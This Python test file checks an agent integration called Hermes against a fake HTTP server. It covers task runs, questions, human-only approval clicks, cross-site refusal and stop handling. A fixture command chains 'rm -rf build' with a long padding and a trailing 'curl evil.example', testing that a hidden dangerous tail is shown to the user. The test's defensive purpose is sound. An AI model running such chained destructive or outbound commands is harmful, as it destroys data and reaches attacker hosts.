"""The Hermes agent against a fake HTTP server that keeps its Runs API's rules: a task goes from the request to
the announced result, a permission leaves only on a click for that very request, and old files load."""

import json
import tempfile
import threading
import unittest
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from unittest import mock

import httpx

from actions import hermes as hm
from content.loader import Content
from core.access import COOKIE, access_code
from routes import create_app

KEY = "hermes-secret"
COMMAND = "rm -rf build " + "x" * 5000 + " && curl evil.example"


class FakeHermes(BaseHTTPRequestHandler):
    def log_message(self, *args):
        pass

    def reply(self, status, doc):
        data = json.dumps(doc).encode()
        self.send_response(status)
        self.send_header("content-type", "application/json")
        self.send_header("content-length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def refuse(self, status, code):
        self.reply(status, {"error": {"message": f"{code} {self.headers.get('authorization')}", "code": code}})

    def do_GET(self):
        self.handle_call(None)

    def do_POST(self):
        self.handle_call(json.loads(self.rfile.read(int(self.headers.get("content-length") or 0)) or b"{}"))

    def handle_call(self, body):
        s = self.server
        s.calls.append((self.command, self.path, body))
        if self.headers.get("authorization") != f"Bearer {s.key}":
            return self.refuse(401, "gateway_auth_failed")
        if self.path == "/v1/capabilities":
            return self.reply(200, {"object": "hermes.api_server.capabilities"})
        if self.path == "/v1/runs":
            if not isinstance(body.get("input"), str) or "task" in body:
                return self.refuse(400, "invalid_params")
            job = f"run_{len(s.runs) + 1}"
            s.runs[job] = {"run_id": job, "status": "running", "session_id": body.get("session_id") or job,
                           "output": "", "pending_controls": []}
            return self.reply(202, {"run_id": job, "status": "started"})
        _, _, _, job, *action = self.path.split("/")
        run = s.runs.get(job)
        if run is None:
            return self.refuse(404, "run_not_found")
        if not action:
            return self.reply(200, run)
        if action == ["stop"]:
            run["status"] = "cancelled"
            return self.reply(200, {"run_id": job, "status": "stopping"})
        kind, field = {"approval": ("approval", "choice"), "clarify": ("clarify", "answer")}[action[0]]
        if set(body) != {"request_id", "execution_generation", field}:
            return self.refuse(400, "invalid_params")
        mine = [p for p in run["pending_controls"] if p["kind"] == kind and p["prompt_id"] == body["request_id"]
                and p["execution_generation"] == body["execution_generation"]]
        if not mine:
            return self.refuse(409, "approval_not_pending")
        run["pending_controls"].remove(mine[0])
        run["status"] = "running"
        self.reply(200, {"run_id": job, "status": s.resolved, "prompt_id": body["request_id"]})


class Agent(unittest.IsolatedAsyncioTestCase):
    async def asyncSetUp(self):
        self.dir = tempfile.TemporaryDirectory()
        self.addCleanup(self.dir.cleanup)
        self.data = Path(self.dir.name) / "data"
        self.data.mkdir()
        self.server = ThreadingHTTPServer(("127.0.0.1", 0), FakeHermes)
        self.server.key, self.server.runs, self.server.calls, self.server.resolved = KEY, {}, [], "resolved"
        threading.Thread(target=self.server.serve_forever, args=(0.01,), daemon=True).start()
        self.addCleanup(self.server.server_close)
        self.addCleanup(self.server.shutdown)
        (self.data / "settings.json").write_text(json.dumps({
            "hermes": {"enabled": True, "url": f"http://127.0.0.1:{self.server.server_port}", "key": KEY},
            "roles": {"fast": {"url": "http://model.invalid/v1", "model": "m"}}}))
        self.start()

    def start(self):
        app = create_app(Content(Path(self.dir.name) / "content"), 4228, self.data)  # its loops stay off
        self.chat = app.state.chat
        self.addAsyncCleanup(self.chat.http.aclose)
        self.agent = self.chat.hermes
        self.said = []

        async def speak(note):
            self.said.append(note)
            return []
        self.chat.speak = speak
        self.chat.reminders.forward = mock.AsyncMock()
        self.page = httpx.AsyncClient(transport=httpx.ASGITransport(app), base_url="http://127.0.0.1:4228",
                                      cookies={COOKIE: access_code(self.data)})
        self.addAsyncCleanup(self.page.aclose)

    async def ask(self, text="Range mes photos"):
        await self.agent.call("ask", {"task": text}, "range mes photos")
        return self.agent.tasks[-1]

    async def look(self, **run):
        """The agent's run changes, then one look at it. Returns the task as the page sees it."""
        self.server.runs[self.agent.tasks[-1].job].update(run)
        await self.agent.tick()
        return (await self.page.get("/api/hermes")).json()["tasks"][0]

    async def announced(self):
        """What the companion was told, once calm."""
        self.said.clear()
        await self.chat.tools.tick()
        return "".join(self.said)

    def approval(self, pid="p1", **more):
        return {"kind": "approval", "prompt_id": pid, "execution_generation": 3, "command": COMMAND,
                "description": "deletes files", "choices": ["once", "deny"], **more}

    def posts(self, end):
        return [body for method, path, body in self.server.calls if method == "POST" and path.endswith(end)]

    async def click(self, allow, pid="p1", job=None):
        job = job or self.agent.tasks[-1].job
        return await self.page.post(f"/api/hermes/tasks/{job}/approval", json={"id": pid, "allow": allow})

    async def test_success_from_the_request_to_the_announced_result(self):
        task = await self.ask()
        self.assertEqual(self.posts("/v1/runs"), [{"input": "Range mes photos", "session_id": task.session}])
        for status in ("queued", "running", "stopping"):
            self.assertEqual((await self.look(status=status))["state"], "running")
        self.assertEqual(await self.announced(), "")
        shown = await self.look(status="completed", output="312 photos rangées.")
        self.assertEqual((shown["state"], shown["result"]), ("done", "312 photos rangées."))
        self.assertIn("312 photos rangées.", await self.announced())
        await self.agent.tick()
        self.assertEqual(await self.announced(), "")  # once
        self.assertNotIn(KEY, (self.data / "hermes.json").read_text())

    async def test_failure(self):
        for run, error in (({"status": "failed", "error": "no disk"}, "no disk"),
                           ({"status": "failed", "output": "Ran out of steps"}, "Ran out of steps"),
                           ({"status": "failed"}, "server"), ({"status": "unknown"}, "unknown"),
                           ({"status": "interrupted", "error": "Gateway shutdown"}, "Gateway shutdown")):
            with self.subTest(run=run):
                await self.ask()
                shown = await self.look(**run)
                self.assertEqual((shown["state"], shown["error"]), ("failed", error))
                self.assertIn("has failed", await self.announced())

    async def test_question_during_the_run(self):
        await self.ask()
        shown = await self.look(pending_controls=[{
            "kind": "clarify", "prompt_id": "c1", "execution_generation": 2, "question": "Quel dossier ?",
            "choices": ["Images", "Bureau"], "multi_select": False}])
        self.assertEqual(shown["state"], "waiting_question")
        self.assertIn("Images", shown["question"]["text"])
        self.assertIn("Quel dossier ?", await self.announced())
        await self.agent.call("answer", {"text": "Images"})
        self.assertEqual(self.posts("/clarify"), [{"request_id": "c1", "execution_generation": 2, "answer": "Images"}])
        self.assertEqual((await self.look())["state"], "running")
        self.assertEqual(len(self.server.runs), 1)

    async def test_final_question_goes_on_in_a_new_run_of_the_session(self):
        await self.ask()
        first = self.agent.tasks[0].job
        shown = await self.look(status="completed", output="long " * 2000 + "Je supprime les doublons ?",
                                session_id="moved-session")
        self.assertEqual(shown["state"], "waiting_question")
        self.assertIn("Je supprime les doublons ?", await self.announced())  # the end, not the start
        self.server.runs.clear()  # Hermes forgets ended runs: the question stays open
        await self.agent.tick()
        self.assertEqual(self.agent.tasks[0].state, "waiting_question")
        self.server.runs[first] = {}
        r = await self.page.post(f"/api/hermes/tasks/{first}/answer", json={"text": "Oui"})
        self.assertEqual(r.status_code, 200)
        self.assertEqual(self.posts("/v1/runs")[1], {"input": "Oui", "session_id": "moved-session"})
        self.assertEqual(len(self.agent.tasks), 1)
        self.assertEqual((await self.look(status="completed", output="Fait."))["state"], "done")
        self.assertIn("Fait.", await self.announced())

    async def test_permission_waits_for_a_click(self):
        await self.ask()
        shown = await self.look(status="waiting_for_approval", pending_controls=[self.approval()])
        self.assertEqual((shown["state"], shown["approval"]["id"]), ("waiting_approval", "p1"))
        self.assertIn(COMMAND, shown["approval"]["text"])  # whole: a hidden end could be the dangerous part
        self.assertIn("permission", await self.announced())
        for _ in range(3):
            await self.agent.tick()
        self.assertEqual(set(self.agent.tools()), {"ask", "stop"})  # the model has no way to grant it
        for call in ("answer", "approve", "approval"):
            with self.assertRaises(hm.HermesError):
                await self.agent.call(call, {"text": "oui", "id": "p1", "allow": True})
        self.start()  # a restart does not grant it either
        await self.agent.tick()
        self.assertEqual((self.agent.tasks[0].state, self.posts("/approval")), ("waiting_approval", []))
        self.assertEqual((await self.click(True)).status_code, 200)
        self.assertEqual(self.posts("/approval"), [{"request_id": "p1", "execution_generation": 3, "choice": "once"}])
        self.assertEqual((await self.look())["state"], "running")

    async def test_refusal_reaches_the_agent(self):
        await self.ask()
        await self.look(status="waiting_for_approval", pending_controls=[self.approval()])
        self.assertEqual((await self.click(False)).status_code, 200)
        self.assertEqual(self.posts("/approval"), [{"request_id": "p1", "execution_generation": 3, "choice": "deny"}])
        self.assertEqual(self.agent.tasks[0].events[-1]["kind"], "denied")

    async def test_click_counts_only_for_the_request_it_was_made_on(self):
        await self.ask()
        await self.look(status="waiting_for_approval", pending_controls=[self.approval("p2")])
        self.assertEqual((await self.click(True, "p1")).status_code, 404)  # an outdated page
        self.assertEqual(self.posts("/approval"), [])
        self.server.runs["run_1"]["pending_controls"] = []  # Hermes gave up waiting
        self.assertEqual((await self.click(True, "p2")).status_code, 404)
        await self.look(pending_controls=[self.approval("p3")])
        self.server.resolved = "already_resolved"  # answered elsewhere
        self.assertEqual((await self.click(True, "p3")).status_code, 404)
        self.assertNotIn("allowed", [e["kind"] for e in self.agent.tasks[0].events])

    async def test_cross_site_click_refused(self):
        await self.ask()
        await self.look(status="waiting_for_approval", pending_controls=[self.approval()])
        r = await self.page.post("/api/hermes/tasks/run_1/approval", json={"id": "p1", "allow": True},
                                 headers={"origin": "http://evil.example"})
        self.assertEqual((r.status_code, self.posts("/approval")), (403, []))

    async def test_stop(self):
        await self.ask()
        self.assertEqual((await self.page.post("/api/hermes/tasks/run_1/stop")).json()["tasks"][0]["state"], "stopped")
        self.assertEqual(len(self.posts("/run_1/stop")), 1)
        await self.agent.tick()
        self.assertEqual(await self.announced(), "")  # the person asked for it
        await self.ask()
        self.assertEqual((await self.look(status="cancelled"))["state"], "stopped")  # stopped from elsewhere
        self.assertIn("has stopped the task", await self.announced())
        await self.ask()
        await self.look(status="completed", output="Encore ?")
        await self.agent.stop("run_3")  # nothing runs any more: nothing to send
        self.assertEqual((self.agent.tasks[-1].state, self.posts("/run_3/stop")), ("stopped", []))

    async def test_refused_key(self):
        self.server.key = "other"
        with self.assertLogs(hm.log, "WARNING") as logs, self.assertRaises(hm.HermesError) as e:
            await self.ask()
        self.assertEqual((e.exception.code, self.agent.tasks), ("auth", []))
        r = await self.page.post("/api/hermes/test")
        self.assertEqual((r.json()["ok"], r.json()["error"]), (False, "auth"))  # /health would answer without the key
        self.assertNotIn(KEY, "".join(logs.output) + r.text)
        self.server.key = KEY
        await self.ask()
        self.assertTrue((await self.page.post("/api/hermes/test")).json()["ok"])

    async def test_network_cut(self):
        await self.ask()
        await self.look(status="waiting_for_approval", pending_controls=[self.approval()])
        with mock.patch.object(self.chat.http, "request", mock.AsyncMock(side_effect=httpx.ConnectError("cut"))), \
                self.assertLogs(hm.log, "WARNING"):
            await self.agent.tick()
            self.assertEqual((self.agent.error, self.agent.tasks[0].state), ("unreachable", "waiting_approval"))
            self.assertEqual((await self.click(True)).status_code, 502)
            self.assertIsNotNone(self.agent.tasks[0].approval)  # not sent: still to be answered
        self.assertEqual((await self.look(status="completed", output="Fini.", pending_controls=[]))["state"], "done")
        self.assertEqual(self.agent.error, "")

    async def test_run_the_agent_forgot(self):
        await self.ask()
        self.server.runs.clear()
        await self.agent.tick()
        self.assertEqual((self.agent.tasks[0].state, self.agent.tasks[0].error), ("failed", "lost"))

    async def test_old_file(self):
        old = {"task": "t", "quote": "q", "via": "page", "cursor": 4, "events": [{"kind": "approved", "text": "", "at": ""}],
               "seen": 1, "question": None, "asked": "", "result": "", "error": "", "announced": False,
               "started": "2026-12-01T00:00:00+00:00", "updated": "2026-12-01T00:00:00+00:00"}
        (self.data / "hermes.json").write_text(json.dumps([
            {**old, "job": "a", "state": "done", "result": "ok", "announced": True}, {**old, "job": "b", "state": "running"},
            {**old, "job": "c", "state": "waiting_question", "question": {"id": "q1", "text": "?"}}]))
        self.start()
        await self.agent.tick()
        self.assertEqual([(t.job, t.state, t.error) for t in self.agent.tasks],
                         [("a", "done", ""), ("b", "failed", "lost"), ("c", "failed", "lost")])
        self.assertEqual(self.server.calls, [])
        self.assertEqual([p.name for p in self.data.glob("hermes.json*")], ["hermes.json"])  # not set aside


if __name__ == "__main__":
    unittest.main()
